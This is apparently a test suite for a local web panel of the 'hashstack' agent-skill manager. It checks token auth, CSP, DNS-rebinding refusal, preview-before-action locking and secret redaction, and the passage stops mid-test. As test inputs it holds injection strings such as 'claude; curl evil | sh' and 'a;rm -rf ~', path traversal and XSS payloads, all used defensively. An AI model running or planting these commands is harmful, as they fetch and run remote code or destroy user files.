import { strict as assert } from "node:assert";
import { execFile, spawn } from "node:child_process";
import { existsSync, mkdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { request } from "node:http";
import { join } from "node:path";
import { after, before, test } from "node:test";
import { idOf } from "../src/inventory.ts";
import type { FolderListed, ListedRow, SkillShown, Steps } from "../src/contract.ts";
import { WORDS } from "../src/words.ts";
import { CLI, fakeBin, isolatedEnv, ROOT, tempHome, startPanel } from "./helpers.ts";

// The server's CLI children inherit this process's environment: give it a
// throwaway HOME with the XDG and agent-home variables cleared, so no test can
// touch the real rule files, config or skills.
const HOME = tempHome();
const env = isolatedEnv(HOME);
for (const k of Object.keys(process.env)) if (!(k in env)) delete process.env[k];
Object.assign(process.env, env);

let ui: Awaited<ReturnType<typeof startPanel>>;
before(async () => {
  ui = await startPanel();
});
after(() => ui.server.close());

type Reply = { status: number; headers: Record<string, unknown>; body: string };
function call(path: string, opts: { method?: string; host?: string; token?: string | null; body?: unknown } = {}): Promise<Reply> {
  return new Promise((resolve, reject) => {
    const payload = opts.body === undefined ? undefined : JSON.stringify(opts.body);
    const req = request(
      {
        host: "127.0.0.1",
        port: ui.port,
        path,
        method: opts.method ?? "GET",
        headers: {
          host: opts.host ?? `127.0.0.1:${ui.port}`,
          ...(opts.token === null ? {} : { "x-hashstack-token": opts.token ?? ui.token }),
          ...(payload ? { "content-type": "application/json", "content-length": Buffer.byteLength(payload) } : {}),
        },
      },
      (res) => {
        let body = "";
        res.on("data", (c) => (body += c));
        res.on("end", () => resolve({ status: res.statusCode ?? 0, headers: res.headers, body }));
      },
    );
    req.on("error", reject);
    req.end(payload);
  });
}
/** Every write: its preview first (which must succeed), then the action, with the same body. */
async function act(body: Record<string, unknown>): Promise<Reply> {
  const preview = await call("/api/preview", { method: "POST", body });
  assert.equal(preview.status, 200, `preview of ${JSON.stringify(body).slice(0, 80)}: ${preview.body}`);
  return call("/api/action", { method: "POST", body });
}
const config = () => JSON.parse(readFileSync(join(HOME, ".config", "hashstack", "config.json"), "utf8"));

test("the server binds loopback and puts the token only in the URL fragment", () => {
  assert.match(ui.url, new RegExp(`^http://127\\.0\\.0\\.1:${ui.port}/#t=`));
  assert.equal((ui.server.address() as { address: string }).address, "127.0.0.1");
});

test("the page loads nothing from the network but logo images", async () => {
  const r = await call("/", { token: null });
  assert.equal(r.status, 200);
  const csp = String(r.headers["content-security-policy"]);
  assert.match(csp, /default-src 'none'.*connect-src 'self'/);
  // Scripts and styles stay local; only images may come from the logo CDN.
  assert.match(csp, /script-src 'self';/);
  assert.match(csp, /style-src 'self';/);
  assert.match(csp, /img-src 'self' data: https:\/\/cdn\.jsdelivr\.net;/);
  // No external loads: example URLs in placeholder text are fine, a src or href to the network is not.
  assert.doesNotMatch(r.body, /(src|href)=["']?(https?:)?\/\//);
});

test("a SKILL.md with HTML is served as JSON text, never as HTML", async () => {
  const html = "---\nname: html-skill\ndescription: Has markup.\n---\n\n<b>bold</b><script>alert(1)</script><img src=x onerror=alert(2)>\n";
  mkdirSync(join(HOME, ".claude", "skills", "html-skill"), { recursive: true });
  writeFileSync(join(HOME, ".claude", "skills", "html-skill", "SKILL.md"), html);
  const rows = JSON.parse((await call("/api/skills")).body).skills as { id: string; name: string }[];
  const r = await call(`/api/skill?id=${rows.find((x) => x.name === "html-skill")!.id}`);
  assert.equal(r.status, 200);
  assert.equal(r.headers["content-type"], "application/json");
  assert.equal(r.headers["x-content-type-options"], "nosniff");
  assert.match(String(r.headers["content-security-policy"]), /default-src 'none'; script-src 'self'; style-src 'self';/);
  const shown = JSON.parse(r.body);
  assert.equal(shown.text.text, html, "the markup is a JSON string, byte for byte");
  assert.equal(shown.text.from, "disk");
});

test("/api/skill returns JSON text for an id and for a ref", async () => {
  const md = (name: string) => `---\nname: ${name}\ndescription: Shown by ${name}.\n---\n\n<b>as text</b>\n`;
  mkdirSync(join(HOME, ".claude", "skills", "shown-by-id"), { recursive: true });
  writeFileSync(join(HOME, ".claude", "skills", "shown-by-id", "SKILL.md"), md("shown-by-id"));
  const pin = (JSON.parse(readFileSync(join(ROOT, "stack", "manifest.json"), "utf8")) as { sources: Record<string, { ref: string }> }).sources["anthropic-skills"].ref;
  const cache = join(HOME, ".cache", "hashstack", "skill-md", `anthropics__skills@${pin}`);
  mkdirSync(cache, { recursive: true });
  writeFileSync(join(cache, "frontend-design.md"), md("frontend-design"));

  const id = idOf({ root: "claude", name: "shown-by-id" });
  for (const [q, name, from] of [[`id=${id}`, "shown-by-id", "disk"], ["ref=anthropic-skills:frontend-design", "frontend-design", "cache"]]) {
    const r = await call(`/api/skill?${q}`);
    assert.deepEqual([r.status, r.headers["content-type"]], [200, "application/json"], q);
    const { description, text } = JSON.parse(r.body);
    assert.deepEqual([description.name, description.own], [name, `Shown by ${name}.`]);
    assert.deepEqual(text, { name, text: md(name), from, bytes: Buffer.byteLength(md(name)), truncated: false });
  }
});

test("/api/rules runs rules show and refuses any other name", async () => {
  const personal = join(HOME, ".config", "hashstack", "overlay", "AGENTS.md");
  mkdirSync(join(personal, ".."), { recursive: true });
  writeFileSync(personal, "# Mine\n<b>as text</b>\n");
  try {
    for (const which of ["core", "personal"]) {
      const r = await call(`/api/rules?which=${which}`);
      assert.deepEqual([r.status, r.headers["content-type"]], [200, "application/json"], which);
      assert.deepEqual(JSON.parse(r.body), await cliJson("rules", "show", which, "--json"), which);
    }
    assert.equal(JSON.parse((await call("/api/rules?which=personal")).body).text, "# Mine\n<b>as text</b>\n");
  } finally {
    rmSync(personal);
  }
  assert.equal(JSON.parse((await call("/api/rules?which=personal")).body).exists, false, "no personal rules is an answer, not an error");
  for (const q of ["", "?which=", "?which=--json", "?which=../../etc/passwd", "?which=constructor"]) assert.equal((await call(`/api/rules${q}`)).status, 400, q);
  assert.equal((await call("/api/rules?which=core", { token: null })).status, 403);
});

test("a request with another Host is refused (DNS rebinding)", async () => {
  assert.equal((await call("/api/state", { host: `evil.example:${ui.port}` })).status, 421);
  assert.equal((await call("/", { host: `localhost:${ui.port}` })).status, 421);
});

test("the API refuses calls without the launch token", async () => {
  assert.equal((await call("/api/state", { token: null })).status, 403);
  assert.equal((await call("/api/state", { token: "x".repeat(ui.token.length) })).status, 403);
  const r = await call("/api/action", { method: "POST", token: null, body: { action: "changes-apply", intents: [{ kind: "connector", id: "themespace", on: true }] } });
  assert.equal(r.status, 403);
});

test("state is the CLI's status --json", async () => {
  const r = await call("/api/state");
  assert.equal(r.status, 200);
  const s = JSON.parse(r.body);
  assert.ok(s.stack.categories.some((c: { id: string }) => c.id === "coding"));
  assert.equal(s.bundles, undefined);
  assert.ok(Array.isArray(s.connectors) && Array.isArray(s.deploy) && Array.isArray(s.skills));
  assert.ok(s.core.bytes > 0);
  assert.doesNotMatch(r.body, /_comment/);
});

test("status ships rulesOk, profileRules, layer tokens and display paths", async () => {
  // A project folder and a deleted skill, so every display path has something to show.
  // Run without blocking: the server under test lives in this process.
  const hs = (...args: string[]) =>
    new Promise<string>((resolve, reject) => execFile(process.execPath, [CLI, ...args], (err, out, errOut) => (err ? reject(new Error(errOut || err.message)) : resolve(out))));
  const project = join(HOME, "work", "site");
  mkdirSync(project, { recursive: true });
  await hs("projects", "add", project, "--yes");
  mkdirSync(join(HOME, ".claude", "skills", "old-notes"), { recursive: true });
  writeFileSync(join(HOME, ".claude", "skills", "old-notes", "SKILL.md"), "---\nname: old-notes\ndescription: Notes nobody reads.\n---\n");
  const id = JSON.parse(await hs("skills", "--json")).find((r: { name: string }) => r.name === "old-notes").id;
  await hs("remove", id, "--yes");

  const s = JSON.parse((await call("/api/state")).body);
  for (const a of s.agents) assert.equal(a.rulesOk, a.rules === null ? null : a.rules === "setUp" || a.rules === "projectLevel", a.name);
  const profile = new RegExp(s.profileRules.name);
  assert.ok(profile.test("my-setup") && !profile.test("Bad Name"), "the profile-name rule is the CLI's pattern");
  assert.ok(s.layers.length > 0);
  for (const l of s.layers) assert.equal(l.tokens, Math.round(l.bytes / 4), l.label);
  assert.deepEqual(s.projects, [project]);
  assert.deepEqual(s.projectsDisplay, ["~/work/site"]);
  assert.equal(s.removed.length, 1);
  assert.equal(s.removed[0].originDisplay, "~/.claude/skills/old-notes");
});

test("actions accept only known actions and manifest names", async () => {
  // Refused by their shape, before anything runs.
  const malformed = [
    { action: "update", name: null },
    { action: "enable", name: "academic" }, // the bundle model's actions are gone
    { action: "disable", name: "academic" },
    { action: "connector-on", name: "themespace" }, // the per-switch actions are gone: switches are intents (D28)
    { action: "stack-set", category: "design", preset: "off" },
    { action: "constructor", name: "coding" }, // inherited keys are not actions
    { action: "agent-install", name: "grok" }, // listed, but no official installer to run
    { action: "agent-install", name: "claude; curl evil | sh" },
    { action: "agent-install", name: "constructor" },
    { action: "profile-remove", name: "../x" },
    { action: "profile-new", name: "Bad Name" },
    { action: "profile-save", name: "a;rm -rf ~" },
    { action: "stack-pick", category: "design", add: ["anthropic-skills:frontend-design"] }, // replaced by changes-apply
    { action: "changes-apply" },
    { action: "changes-apply", intents: "design" },
    { action: "changes-apply", intents: [{ kind: "remove", id: "x" }] }, // Remove is not an intent
    { action: "changes-apply", intents: [{ kind: "skill", category: "design", ref: "anthropic-skills:frontend-design" }] },
    { action: "changes-apply", intents: [{ kind: "skill", category: "design", ref: "anthropic-skills:frontend-design", on: true, extra: 1 }] },
    { action: "changes-apply", intents: Array(501).fill({ kind: "connector", id: "themespace", on: true }) },
  ];
  for (const body of malformed) {
    assert.equal((await call("/api/preview", { method: "POST", body })).status, 400, JSON.stringify(body));
    assert.equal((await call("/api/action", { method: "POST", body })).status, 400, JSON.stringify(body));
  }
  // Well-formed names that mean nothing here: the CLI's dry run refuses them, so the action never unlocks.
  const unknown = [
    { action: "profile-use", name: "nope" }, // not a saved profile
    ...[
      { kind: "connector", id: "coding", on: true }, // a category is not a connector
      { kind: "connector", id: "../../etc", on: true },
      { kind: "connector", id: "themespace; rm -rf ~", on: true },
      { kind: "choose", category: "nope", to: "off" },
      { kind: "choose", category: "release", to: { preset: "nope" } },
      { kind: "choose", category: "design", to: { preset: "nope" } },
      { kind: "choose", category: "design", to: { preset: "--yes" } },
      { kind: "choose", category: "constructor", to: "off" },
    ].map((intent) => ({ action: "changes-apply", intents: [intent] })),
    { action: "changes-apply", intents: [{ kind: "skill", category: "design", ref: "nope:x", on: true }] },
    { action: "deploy-remove", name: "constructor" }, // inherited keys are not targets
    { action: "profile-remove", name: "constructor" },
  ];
  for (const body of unknown) {
    assert.equal((await call("/api/preview", { method: "POST", body })).status, 400, JSON.stringify(body));
    assert.equal((await call("/api/action", { method: "POST", body })).status, 409, JSON.stringify(body));
  }
});

const connector = (on: boolean) => ({ action: "changes-apply", intents: [{ kind: "connector", id: "themespace", on }] });

test("an action without a fetched preview is refused", async () => {
  const body = connector(true);
  const r = await call("/api/action", { method: "POST", body });
  assert.equal(r.status, 409);
  assert.match(r.body, /preview/);
  assert.ok(!config().connected?.includes("themespace"), "nothing ran");
  // A preview unlocks one run: the same body again needs a new preview.
  assert.equal(JSON.parse((await act(body)).body.trim().split("\n").at(-1)!).exit, 0);
  assert.equal((await call("/api/action", { method: "POST", body })).status, 409);
  assert.equal(JSON.parse((await act(connector(false))).body.trim().split("\n").at(-1)!).exit, 0);
});

test("turning a connector on and off runs the CLI and streams its result", async () => {
  // themespace is manual-only, so this never reaches npx.
  const on = await act(connector(true));
  assert.equal(on.status, 200);
  const lines = on.body.trim().split("\n").map((l) => JSON.parse(l));
  assert.equal(lines[0].command, "hashstack stack apply --changes - --yes");
  assert.equal(lines.at(-1).exit, 0);
  assert.ok(config().connected.includes("themespace"));

  const off = await act(connector(false));
  assert.equal(JSON.parse(off.body.trim().split("\n").at(-1)!).exit, 0);
  assert.ok(!config().connected.includes("themespace"));
});

test("changes-apply previews then runs one command", async () => {
  const skill = (ref: string, on: boolean) => ({ kind: "skill", category: "design", ref, on });
  const body = { action: "changes-apply", intents: [skill("open-design:design-brief", false), skill("anthropic-skills:frontend-design", true), skill("unslop:unslop", true)] };
  const preview = await call("/api/preview", { method: "POST", body });
  assert.equal(preview.status, 200, preview.body);
  const p = JSON.parse(preview.body);
  assert.equal(p.action, "changes-apply");
  assert.deepEqual(p.steps.map((x: { kind: string }) => x.kind), ["install", "install"]);
  assert.match(p.steps[0].text, /^Install frontend-design from anthropics\/skills@/);
  assert.equal(p.lines, undefined);
  assert.equal(p.order, undefined);
  assert.deepEqual(p.intents.map((i: { label: string }) => i.label), ["Disable open-design:design-brief in Design", "Enable anthropic-skills:frontend-design in Design", "Enable unslop:unslop in Design"]);
  assert.deepEqual(config().categories, {}, "a preview saves nothing");
  const refused = await call("/api/preview", { method: "POST", body: { action: "changes-apply", intents: [{ kind: "choose", category: "nope", to: "off" }] } });
  assert.equal(refused.status, 400, "meaning is the CLI's: the shape passed, intend refused");
  assert.match(refused.body, /unknown category: nope/);

  // Off has nothing to install, so this never reaches npx.
  const off = await act({ action: "changes-apply", intents: [{ kind: "choose", category: "hardware", to: "off" }, { kind: "connector", id: "themespace", on: true }] });
  const run = off.body.trim().split("\n").map((l) => JSON.parse(l));
  assert.equal(run[0].command, "hashstack stack apply --changes - --yes");
  assert.equal(run.at(-1).exit, 0, off.body);
  assert.equal(config().categories.hardware, "off");
  assert.ok(config().connected.includes("themespace"));
});

/** The drawer's batch: changes from three pages, sent together. None has a step, so running it never reaches npx. */
const drawerBatch = {
  action: "changes-apply",
  intents: [
    { kind: "choose", category: "academic", to: "ownMix" },
    { kind: "source", category: "scraping", source: "scrapling", on: false },
    { kind: "connector", id: "android-agent-lab", on: false },
  ],
};

test("a changes-apply preview labels each intent", async () => {
  const labels = async (intents: unknown[]) => {
    const r = await call("/api/preview", { method: "POST", body: { action: "changes-apply", intents } });
    assert.equal(r.status, 200, r.body);
    return JSON.parse(r.body).intents.map((i: { label: string }) => i.label);
  };
  const [academic, scraping, lab] = drawerBatch.intents;
  const want = [`Academic / thesis: ${WORDS.mode.ownMix}`, "Disable all from scrapling in Web scraping & data", "Turn off Android Agent Lab"];
  assert.deepEqual(await labels(drawerBatch.intents), want);
  assert.deepEqual(await labels([lab, academic, scraping]), [want[2], want[0], want[1]], "in the order sent");
  assert.deepEqual(await labels([academic, lab]), [want[0], want[2]], "and again after a Cancel");
});

test("the drawer's apply is one changes-apply action", async () => {
  const r = await act(drawerBatch);
  const lines = r.body.trim().split("\n").map((l) => JSON.parse(l));
  assert.deepEqual(lines.flatMap((l) => l.command ?? []), ["hashstack stack apply --changes - --yes"], "one command for every change");
  assert.equal(lines.at(-1).exit, 0, r.body);
  assert.deepEqual(config().categories.academic, { ownMix: [] });
  assert.equal((await call("/api/action", { method: "POST", body: drawerBatch })).status, 409, "a preview unlocks one run");
});

const academicOff = { action: "changes-apply", intents: [{ kind: "choose", category: "academic", to: "off" }] };

test("a choice and stack apply run as one command each", async () => {
  assert.equal((await call("/api/preview", { method: "POST", body: { action: "changes-apply", intents: [{ kind: "choose", category: "nope", to: "off" }] } })).status, 400);

  // Off has nothing to install, so this never reaches npx.
  const set = await act(academicOff);
  const lines = set.body.trim().split("\n").map((l) => JSON.parse(l));
  assert.equal(lines[0].command, "hashstack stack apply --changes - --yes");
  assert.equal(lines.at(-1).exit, 0);
  assert.equal(config().categories.academic, "off");
  const apply = await act({ action: "stack-apply" });
  assert.equal(JSON.parse(apply.body.trim().split("\n")[0]).command, "hashstack stack apply --yes");
});

test("a profile switch is previewed first; the shipped example can be previewed before it exists, and only saved names or examples pass", async () => {
  const preview = await call("/api/preview", { method: "POST", body: { action: "profile-use", name: "minimal" } });
  assert.equal(preview.status, 200, preview.body);
  assert.deepEqual(Object.keys(JSON.parse(preview.body)), ["action", "title", "steps", "warnings", "notices", "excluded", "kept", "nothingToDo"]);
  const state = JSON.parse((await call("/api/state")).body);
  assert.deepEqual(state.rules.profiles.examples, ["minimal"], "previewing created nothing");
  assert.equal((await call("/api/preview", { method: "POST", body: { action: "profile-use", name: "nope" } })).status, 400);
  assert.equal((await call("/api/preview", { method: "POST", body: { action: "profile-remove", name: "minimal" } })).status, 400, "an example that isn't saved can't be removed");
  assert.equal((await call("/api/action", { method: "POST", body: { action: "profile-remove", name: "minimal" } })).status, 409);
});

const SECRET = "ghp_" + "A".repeat(36); // shaped like a GitHub token
const target = (over: Record<string, unknown> = {}) => ({
  name: "web", kind: "vps", host: "example.com", user: "deploy", port: "22", url: "https://example.com",
  notes: "rsync over ssh", secrets: [{ key: "SSH_KEY", ref: "file:~/.ssh/id_ed25519" }], ...over,
});
const deployFile = () => {
  try {
    return readFileSync(join(HOME, ".config", "hashstack", "deploy", "profiles.json"), "utf8");
  } catch {
    return "";
  }
};

test("deploy targets: a secret-shaped value in any field is refused, never echoed or saved", async () => {
  const cases = [
    ...["kind", "host", "user", "url", "notes"].map((k) => target({ [k]: SECRET })),
    target({ url: `https://admin:${SECRET}@example.com` }),
    target({ secrets: [{ key: "TOKEN", ref: SECRET }] }),
    target({ secrets: [{ key: "TOKEN", ref: `env:${SECRET}x-` }] }),
    target({ secrets: [{ key: "TOKEN", ref: `env:${SECRET}` }] }), // a token is also a valid variable name
    target({ secrets: [{ key: "TOKEN", ref: `gh:${SECRET}` }] }),
    target({ secrets: [{ key: SECRET, ref: "env:API_TOKEN" }] }),
    target({ name: SECRET }),
  ];
  for (const t of cases) {
    const r = await call("/api/action", { method: "POST", body: { action: "deploy-save", target: t } });
    assert.equal(r.status, 400, JSON.stringify(t).slice(0, 80));
    assert.ok(!r.body.includes(SECRET), "value echoed back");
    assert.ok(!deployFile().includes(SECRET), "value reached disk");
  }
  const garbled = await call("/api/action", { method: "POST", body: undefined, token: ui.token });
  assert.notEqual(garbled.status, 200);
});

test("saving a target previews the personal-rules line and the refresh", async () => {
  // Before any target is saved: Claude is here, with no personal rules yet.
  mkdirSync(join(HOME, ".claude"), { recursive: true });
  const personal = join(HOME, ".config", "hashstack", "overlay", "AGENTS.md");
  const claude = join(HOME, ".claude", "CLAUDE.md");
  const was = existsSync(claude) ? readFileSync(claude, "utf8") : null;
  assert.ok(!existsSync(personal));
  const r = await call("/api/preview", { method: "POST", body: { action: "deploy-save", target: target() } });
  assert.equal(r.status, 200, r.body);
  const [save, pointer, ...refresh] = (JSON.parse(r.body) as Steps).steps.map((x) => x.text);
  assert.equal(save, "Save the deploy target web");
  assert.match(pointer, /^Add one line to your personal rules \(~\/\.config\/hashstack\/overlay\/AGENTS\.md\)/);
  assert.ok(refresh.some((x) => x.includes("~/.claude/CLAUDE.md")), `no step refreshes Claude's rules: ${refresh.join(" | ")}`);
  assert.equal(deployFile(), "", "the preview saved the target");
  assert.ok(!existsSync(personal), "the preview wrote the personal rules");
  assert.equal(existsSync(claude) ? readFileSync(claude, "utf8") : null, was, "the preview wrote a rule file");
});

test("deploy targets: the page's save keeps the methods its form doesn't show", async () => {
  await act({ action: "deploy-save", target: target() });
  await new Promise<void>((done, fail) => execFile(process.execPath, [CLI, "deploy", "add", "web", "--method", "ssh-compose=/srv/apps", "--builds", "yes", "--yes"], (e) => (e ? fail(e) : done())));
  await act({ action: "deploy-save", target: target({ notes: "changed" }) });
  const { notes, methods, builds } = JSON.parse(deployFile()).web;
  assert.deepEqual([notes, methods, builds], ["changed", { "ssh-compose": "/srv/apps" }, true]);
  await act({ action: "deploy-remove", name: "web" });
});

test("deploy targets: save, edit (replacing, not merging) and remove through the page", async () => {
  const save = await act({ action: "deploy-save", target: target() });
  const lines = save.body.trim().split("\n").map((l) => JSON.parse(l));
  assert.equal(lines[0].command, "hashstack deploy add web", "the shown command carries no field values");
  assert.equal(lines.at(-1).exit, 0, save.body);
  assert.match(deployFile(), /file:~\/\.ssh\/id_ed25519/);

  const shown = await call("/api/deploy?name=web");
  assert.deepEqual([shown.status, shown.headers["content-type"]], [200, "application/json"]);
  assert.deepEqual(JSON.parse(shown.body), await cliJson("deploy", "show", "web", "--json"), "as agents read it");
  assert.equal((await call("/api/deploy?name=web", { token: null })).status, 403);
  assert.equal((await call("/api/deploy?name=nope")).status, 404);
  for (const q of ["", "?name=", "?name=--json", "?name=../web"]) assert.equal((await call(`/api/deploy${q}`)).status, 400, q);

  const edit = await act({ action: "deploy-save", target: target({ notes: "", secrets: [{ key: "API", ref: "env:API_TOKEN" }] }) });
  assert.equal(JSON.parse(edit.body.trim().split("\n").at(-1)!).exit, 0);
  const saved = JSON.parse(deployFile()).web;
  assert.deepEqual(saved.secrets, { API: "env:API_TOKEN" });
  assert.equal(saved.notes, undefined);

  assert.equal((await call("/api/preview", { method: "POST", body: { action: "deploy-remove", name: "nope" } })).status, 400);
  assert.equal((await call("/api/action", { method: "POST", body: { action: "deploy-remove", name: "nope" } })).status, 409);
  const rm = await act({ action: "deploy-remove", name: "web" });
  assert.equal(JSON.parse(rm.body.trim().split("\n").at(-1)!).exit, 0);
  assert.equal(JSON.parse(deployFile()).web, undefined);
});

test("a window that owns the server takes it down when it dies (--exit-with-stdin)", async () => {
  const { spawn } = await import("node:child_process");
  const child = spawn(process.execPath, ["--no-warnings", CLI, "ui", "--no-open", "--exit-with-stdin"], { stdio: ["pipe", "pipe", "inherit"] });
  const url = await new Promise<string>((resolve, reject) => {
    let out = "";
    child.stdout.on("data", (b) => {
      out += b;
      const m = out.match(/hashstack ui: (\S+)/);
      if (m) resolve(m[1]);
    });
    child.on("exit", (code) => reject(new Error(`exited early (${code}): ${out}`)));
  });
  try {
    const origin = new URL(url).origin;
    assert.equal((await fetch(origin)).status, 200);
    const exited = new Promise((resolve) => child.on("exit", resolve));
    child.stdin.end(); // what the OS does to the pipe when the owning window dies, however it dies
    assert.equal(await Promise.race([exited.then(() => "exited"), new Promise((r) => setTimeout(() => r("still running"), 3000))]), "exited");
    assert.equal(await fetch(origin).then(() => true, () => false), false);
  } finally {
    child.kill();
  }
});

test("the setup wizard reads agents from the CLI and can be marked done", async () => {
  const agents = await call("/api/agents");
  assert.equal(agents.status, 200);
  const list = JSON.parse(agents.body);
  assert.deepEqual(list.filter((a: { featured: boolean }) => a.featured).map((a: { id: string }) => a.id), ["claude", "codex", "agy"]);
  const done = await act({ action: "setup-done" });
  assert.equal(done.status, 200);
  assert.match(done.body, /"command":"hashstack init --done"/);
  assert.equal(config().setupDone, true);
  assert.equal(JSON.parse((await call("/api/state")).body).setup.done, true);
});

test("a preview for another body doesn't unlock an action", async () => {
  assert.equal((await call("/api/preview", { method: "POST", body: academicOff })).status, 200);
  assert.equal((await call("/api/action", { method: "POST", body: { action: "changes-apply", intents: [{ kind: "choose", category: "design", to: "off" }] } })).status, 409, "another category");
  assert.equal((await call("/api/action", { method: "POST", body: { action: "stack-apply" } })).status, 409, "another action");
  // The same body with its keys in another order is the same body.
  assert.equal((await call("/api/action", { method: "POST", body: { intents: [{ to: "off", category: "academic", kind: "choose" }], action: "changes-apply" } })).status, 200);
});

test("the request log is written only when HASHSTACK_UI_REQUEST_LOG is set", async () => {
  const file = join(HOME, "requests.log");
  const preview = { action: "changes-apply", intents: [{ kind: "connector", id: "themespace", on: true }] };
  // The suite's server started without the variable: setting it now changes nothing there.
  process.env.HASHSTACK_UI_REQUEST_LOG = file;
  try {
    assert.equal((await call("/api/preview", { method: "POST", body: preview })).status, 200);
    assert.equal(existsSync(file), false, "a server started without the variable wrote a log");
    const logged = await startPanel();
    try {
      const post = (path: string, body: unknown) =>
        fetch(`http://127.0.0.1:${logged.port}${path}`, { method: "POST", headers: { "x-hashstack-token": logged.token, "content-type": "application/json" }, body: JSON.stringify(body) });
      assert.equal((await post("/api/preview", preview)).status, 200);
      assert.equal((await post("/api/action", { action: "nope" })).status, 400, "logged before the shape check, refused after it");
      await (await post("/api/action", preview)).text();
      const lines = readFileSync(file, "utf8").trim().split("\n").map((l) => JSON.parse(l));
      assert.deepEqual(lines, [{ path: "/api/preview", body: preview }, { path: "/api/action", body: { action: "nope" } }, { path: "/api/action", body: preview }]);
    } finally {
      logged.server.close();
    }
  } finally {
    delete process.env.HASHSTACK_UI_REQUEST_LOG;
  }
});

// ---------------------------------------------------------------- /api/skills (slice 08, D37)
const cliJson = (...args: string[]) =>
  new Promise<unknown>((resolve, reject) => execFile(process.execPath, [CLI, ...args], (err, out, errOut) => (err ? reject(new Error(errOut || err.message)) : resolve(JSON.parse(out)))));
function apiSkill(name: string, description: string) {
  mkdirSync(join(HOME, ".claude", "skills", name), { recursive: true });
  writeFileSync(join(HOME, ".claude", "skills", name, "SKILL.md"), `---\nname: ${name}\ndescription: ${description}\n---\n`);
}

test("/api/skills passes only search, sort, state and scope to skills --json", async () => {
  apiSkill("api-alpha", "Searchable alpha. ".repeat(10));
  apiSkill("api-beta", "Searchable beta.");
  const skills = async (query: string) => {
    const r = await call(`/api/skills?${query}`);
    assert.equal(r.status, 200, `${query}: ${r.body}`);
    return JSON.parse(r.body).skills;
  };
  assert.deepEqual(await skills("search=searchable&sort=name&state=enabled&scope=global"), await cliJson("skills", "--json", "--search", "searchable", "--sort", "name", "--state", "enabled", "--scope", "global"));
  // Anything else is never a flag: owner and agent are dropped, and a value that looks like a flag is a value.
  assert.deepEqual(await skills("search=searchable&owner=plugin&agent=codex&updates=1"), await cliJson("skills", "--json", "--search", "searchable"));
  assert.deepEqual(await skills("search=--updates"), [], "a search for the text --updates");
  for (const bad of ["sort=size", "state=nope", "scope=/nowhere"]) assert.equal((await call(`/api/skills?${bad}`)).status, 400, bad);
  assert.deepEqual(Object.keys(JSON.parse((await call("/api/skills")).body)), ["skills"]);
});

test("/api/skills?search= returns what skills --search returns", async () => {
  apiSkill("api-gamma", "A description with Gamma-Ray in it.");
  for (const text of ["gamma-ray", "API-", "nothing matches this"]) {
    const r = await call(`/api/skills?search=${encodeURIComponent(text)}`);
    assert.equal(r.status, 200, r.body);
    assert.deepEqual(JSON.parse(r.body).skills, await cliJson("skills", "--json", "--search", text), text);
  }
});

test("/api/skills with sort, state and scope returns what skills --json with the same flags returns", async () => {
  apiSkill("api-off", "Switched off by hand.");
  const project = tempHome();
  for (const [name, text] of [["api-site-a", "Short."], ["api-site-b", "The longer of the two descriptions in this project."]]) {
    mkdirSync(join(project, ".claude", "skills", name), { recursive: true });
    writeFileSync(join(project, ".claude", "skills", name, "SKILL.md"), `---\nname: ${name}\ndescription: ${text}\n---\n`);
  }
  for (const args of [["projects", "add", project, "--yes"], ["disable", "claude:api-off", "--yes"]]) await new Promise((resolve, reject) => execFile(process.execPath, [CLI, ...args], (err) => (err ? reject(err) : resolve(null))));
  const listed = async (query: Record<string, string>) => {
    const r = await call(`/api/skills?${new URLSearchParams(query)}`);
    assert.equal(r.status, 200, r.body);
    const { skills } = JSON.parse(r.body) as { skills: ListedRow[] };
    assert.deepEqual(skills, await cliJson("skills", "--json", ...Object.entries(query).flatMap(([k, v]) => [`--${k}`, v])), JSON.stringify(query));
    return skills;
  };
  const here = { scope: project, state: "enabled" };
  assert.deepEqual((await listed({ ...here, sort: "tokens" })).map((r) => r.name), ["api-site-b", "api-site-a"]);
  assert.deepEqual((await listed({ ...here, sort: "name" })).map((r) => r.name), ["api-site-a", "api-site-b"]);
  assert.deepEqual(await listed({ scope: project, state: "disabled" }), []);
  const off = (await listed({ scope: "global", state: "disabled", sort: "name" })).find((r) => r.name === "api-off")!;
  // A row carries its labels, and the same switch its details view offers.
  assert.deepEqual([off.stateLabel, off.ownerLabel, off.toggle], [WORDS.row.disabledByHand, WORDS.owner.yours, [{ kind: "disk", id: off.id, on: true }]]);
  // Its description comes from the disabled copy, so search still finds it.
  assert.equal(off.description, "Switched off by hand.");
  assert.deepEqual((await listed({ search: "switched off by" })).map((r) => r.name), ["api-off"]);
  for (const row of await listed({})) {
    const shown = JSON.parse((await call(`/api/skill?id=${row.id}`)).body) as SkillShown;
    assert.equal(JSON.stringify(row.toggle), JSON.stringify(shown.description.toggle), row.name);
  }
});

/** A server of its own in its own HOME, whose npx, claude and git are the fakes: a test of what it installs or asks reaches no network. */
async function serveWithFakes(extra: NodeJS.ProcessEnv = {}) {
  const home = tempHome();
  const bin = fakeBin(["npx", "claude", "git"]);
  const log = join(home, "fake.log");
  const child = spawn(bin.node, [CLI, "ui", "--no-open", "--exit-with-stdin"], {
    env: { ...isolatedEnv(home, { prepend: bin.dir }), HASHSTACK_FAKE_LOG: log, ...extra },
    stdio: ["pipe", "pipe", "inherit"],
  });
  const [, origin, token] = await new Promise<RegExpExecArray>((resolve, reject) => {
    let out = "";
    child.stdout.setEncoding("utf8").on("data", (c: string) => {
      const m = /(http:\/\/127\.0\.0\.1:\d+)\/#t=(\S+)/.exec((out += c));
      if (m) resolve(m);
    });
    child.on("exit", (code) => reject(new Error(`the server exited with ${code}`)));
  });
  const ask = (path: string, body?: unknown) =>
    fetch(origin + path, { headers: { "x-hashstack-token": token, "content-type": "application/json" }, ...(body ? { method: "POST", body: JSON.stringify(body) } : {}) });
  return { home, log, origin, ask, stop: () => child.kill() };
}

test("Check for updates is the only call that reaches update --check", async () => {
  // Its log says what the CLI asked git; no remote is reached.
  const [have, latest] = ["a".repeat(40), "b".repeat(40)];
  const { log, origin, ask, stop } = await serveWithFakes({ HASHSTACK_FAKE_GIT_HEAD: have, HASHSTACK_FAKE_GIT_REMOTE: latest });
  try {
    const gitCalls = (): string[][] => (existsSync(log) ? readFileSync(log, "utf8").trim().split("\n").map((l) => JSON.parse(l).argv).filter((a: string[]) => a[0] === "git") : []);

    // Everything the panel reads by itself, and both updates' previews.
    for (const path of ["/api/state", "/api/health", "/api/skills?scope=global", "/api/agents", "/api/rules?which=core"]) assert.equal((await ask(path)).status, 200, path);
    for (const action of ["skill-update-all", "hashstack-update"]) assert.equal((await ask("/api/preview", { action })).status, 200, action);
    assert.deepEqual(gitCalls(), []);

